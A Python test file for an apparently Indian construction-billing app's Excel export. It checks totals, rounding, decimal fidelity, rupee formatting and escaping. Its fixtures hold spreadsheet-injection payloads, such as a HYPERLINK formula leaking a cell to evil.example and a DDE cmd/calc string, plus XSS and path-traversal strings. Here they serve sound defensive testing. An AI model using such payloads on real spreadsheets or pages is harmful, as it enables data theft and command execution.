"""The Excel file: worked out again by another program, and fed with text that wants to be a formula."""
import io, zipfile
from decimal import Decimal as D
import formulas, pytest
from openpyxl import Workbook, load_workbook
from milaan.engine import CheckOut
from milaan.export import indian, note, workbook
from milaan.jobs.flow import Solved, View
from milaan.jobs.policy import money, totals
from milaan.types import BillLine, Box, Check, Figure, Paper, Progress, Result, Row, State

EVIL = ['=HYPERLINK("http://evil.example/?"&A1,"open")', "=1+1", "+1+1", "-1+1", "@SUM(1)", "\t=1+1", "\r=1+1", "=cmd|' /C calc'!A0", "http://evil.example/x", "<script>alert(1)</script>", "a\x00b\x07", "x" * 40000]


def bill(lines, checks=(), papers=(), name="Ward 12"):
    v = View({"id": "prj_1", "name": name, "pack": "construction", "release": "r0001", "trace_id": "0" * 32, "state_no": 1}, Solved(list(papers), CheckOut(lines=list(lines), checks=list(checks)), []), list(lines), list(checks), Progress(stage="done", done=1, total=1), 0, [], set(), {"no": 1}); return v


def line(i, q, m, r, a, amount, pay, result=Result.PASS, **k):
    d = lambda x: None if x is None else D(x)
    return BillLine(id=f"l{i}", item_no=str(i), description=k.pop("description", "x"), unit=k.pop("unit", "cum"), claimed_qty=d(q), measured_qty=d(m), claimed_rate=d(r), agreed_rate=d(a), claimed_amount=d(amount), payable_amount=d(pay), result=result, reason=k.pop("reason", "because"), **k)


def worked_out(data: bytes, tmp_path) -> dict:
    """Every cell, calculated by the `formulas` package, which knows nothing of our code."""
    p = tmp_path / "x.xlsx"; p.write_bytes(data); s = formulas.ExcelModel().loads(str(p)).finish().calculate()
    return {k.split("]")[1].replace("'", ""): v.value[0, 0] for k, v in s.items() if hasattr(v, "value") and v.value.shape == (1, 1)}


def test_totals_in_excel_are_our_totals(clerk, engineer, tmp_path):
    pid = clerk.full(); x = clerk.lines(pid); engineer.post(f"/lines/{x['1']['id']}/decision", {"decision": "accept", "reason": "=1+1"}); engineer.post(f"/lines/{x['5']['id']}/decision", {"decision": "hold", "reason": "wait"}); engineer.post(f"/lines/{x['3']['id']}/decision", {"decision": "hold"})
    p = clerk.get(f"/projects/{pid}"); c = worked_out(clerk.get(f"/projects/{pid}/export.xlsx").content, tmp_path)
    assert [f"{c[f'SUMMARY!B{r}']:.2f}" for r in (3, 4, 5, 6)] == [f"{D(p[k]):.2f}" for k in ("claimed", "payable", "held", "waiting")]


def test_every_kind_of_line_gives_the_same_money(tmp_path):
    rows = [("7.5", "7.5", "10", "10", "75.00", "75.00"), ("7.5", "5", "10", "10", "75.00", "50.00"), ("7.5", None, "10", None, "75.00", None), ("1", "1", "1", "1", "10.00", "12.00"), ("1", "1", "1", "1", "-5.00", None)]
    lines = [line(f"{n}{r[:2]}{(d or 'no')[:2]}", *x, Result(r), decision=d, decision_reason="r" if d else None) for n, x in enumerate(rows) for r in ("pass", "hold", "ask", "cannot_check", "note") for d in (None, "paid", "held", "accepted_with_reason")]
    checks = [Check(id="w", rule="advance", stage="final_bill", result=Result.HOLD, title="t", steps=[], rupees=D("333.33")), Check(id="w2", rule="n", stage="final_bill", result=Result.ASK, title="t", steps=[], rupees=D("9999"))]
    c = worked_out(workbook(bill(lines, checks), "https://x"), tmp_path)
    for r, x in enumerate(lines, 2): assert [round(float(c[f"BILL!{k}{r}"]), 2) for k in "PQR"] == [float(m) for m in money(x)], (x.result, x.decision, x.claimed_amount, x.payable_amount)
    t = totals(lines, checks); assert [round(float(c[f"SUMMARY!B{r}"]), 2) for r in (3, 4, 5, 6)] == [float(t[k]) for k in ("claimed", "payable", "held", "waiting")] and t["claimed"] == t["payable"] + t["held"] + t["waiting"]


def test_products_round_exactly(tmp_path):
    """Halves are where ordinary Excel formulas go wrong: 1.005 x 1 must be 1.01."""
    from decimal import ROUND_HALF_UP
    import random
    rnd = random.Random(7); pairs = [("1.005", "1"), ("2.675", "1.00"), ("985.615", "412.50"), ("0.145", "10.00"), ("1.115", "100"), ("12.345", "0.10"), ("3", "7")] + [(f"{rnd.randint(1, 10**7) / 1000:.3f}", f"{rnd.randint(1, 10**6) / 100:.2f}") for _ in range(120)]
    c = worked_out(workbook(bill([line(n, q, q, r, r, "1", "1") for n, (q, r) in enumerate(pairs)]), "https://x"), tmp_path)
    for n, (q, r) in enumerate(pairs, 2): assert f"{c[f'BILL!I{n}']:.2f}" == str((D(q) * D(r)).quantize(D("0.01"), ROUND_HALF_UP)), (q, r)


def test_decimals_are_written_digit_for_digit():
    vals = ["0.1", "1036562.86", "0.070", "123456789012.345", "99999999999999.9"]; data = workbook(bill([line(n, v, v, "1", "1", "1", "1") for n, v in enumerate(vals)]), "https://x"); ws = load_workbook(io.BytesIO(data))["Bill"]
    assert [D(str(ws.cell(r, 4).value)) for r in range(2, 7)] == [D(v) for v in vals] and ws["D4"].number_format == "0.000"   # 0.070 keeps its last zero
    long = "1234567890.1234567"; ws = load_workbook(io.BytesIO(workbook(bill([line(1, long, long, "1", "1", "1", "1")]), "https://x")))["Bill"]; assert ws["D2"].value == long and ws["D2"].data_type == "s"   # more digits than Excel can hold stay text


def test_page_text_never_becomes_a_formula_or_a_link():
    lines = [line(n, "1", "1", "1", "1", "1.00", "1.00", Result.HOLD, description=e, unit=e, reason=e, check_ids=[f"c{n}"], decision="held", decided_by=e, decision_reason=e) for n, e in enumerate(EVIL)]
    checks = [Check(id=f"c{n}", rule=e, stage="x", line_id=f"l{n}", result=Result.HOLD, title=e, steps=[e, e], figures=[f"f{n}"]) for n, e in enumerate(EVIL)]
    rows = [Row(id=f"r{n}", paper_id="p", page_id="pg", order=n, kind="note", item_no=e, figures={"q": Figure(id=f"f{n}", field=e, text=e, state=State.REVIEW, blocker=e, box=Box(page_id='pg"/../=1+1', x0=0, y0=0, x1=1, y1=1))}) for n, e in enumerate(EVIL)]
    data = workbook(bill(lines, checks, [Paper(id="p", project_id="prj_1", kind="other", title="=1+1", page_ids=["pg"], rows=rows)], name="=1+1"), "https://milaan.example"); wb = load_workbook(io.BytesIO(data))
    ours = ("=ROUND(", "=IF("); live = [c.value for ws in wb for row in ws for c in row if c.data_type == "f"]; assert live and all(v.startswith(ours) and "evil" not in v and "cmd" not in v and "1+1" not in v for v in live)
    links = {c.hyperlink.target for ws in wb for row in ws for c in row if c.hyperlink}; assert links == {"https://milaan.example/api/pages/pg%22%2F..%2F%3D1%2B1/image"}
    assert wb["Bill"]["B3"].value == "=1+1" and wb["Bill"]["B3"].data_type == "s" and wb["Bill"]["B3"].quotePrefix
    z = zipfile.ZipFile(io.BytesIO(data)); assert not [n for n in z.namelist() if "external" in n.lower() or "vba" in n.lower() or "dde" in n.lower()]


def test_note_escapes_page_text_and_stays_on_facts():
    v = bill([line(1, "2", "1", "10", "10", "20.00", "10.00", Result.HOLD, description="<script>alert(1)</script>", check_ids=["c"])], [Check(id="c", rule="x", stage="x", line_id="l1", result=Result.HOLD, title="<img src=x onerror=alert(1)>", steps=["a"], rupees=D("10"))], name="<b>W</b>")
    n = note(v); assert "<script>" not in n["html"] and "<img" not in n["html"] and "<b>W" not in n["html"] and "DRAFT" in n["text"] and "Rs 10.00 held" in n["text"]


def test_rupees_the_indian_way(): assert [indian(D(x)) for x in ("0", "999.5", "1000", "3902124", "123456789.05", "-1500")] == ["0.00", "999.50", "1,000.00", "39,02,124.00", "12,34,56,789.05", "-1,500.00"]
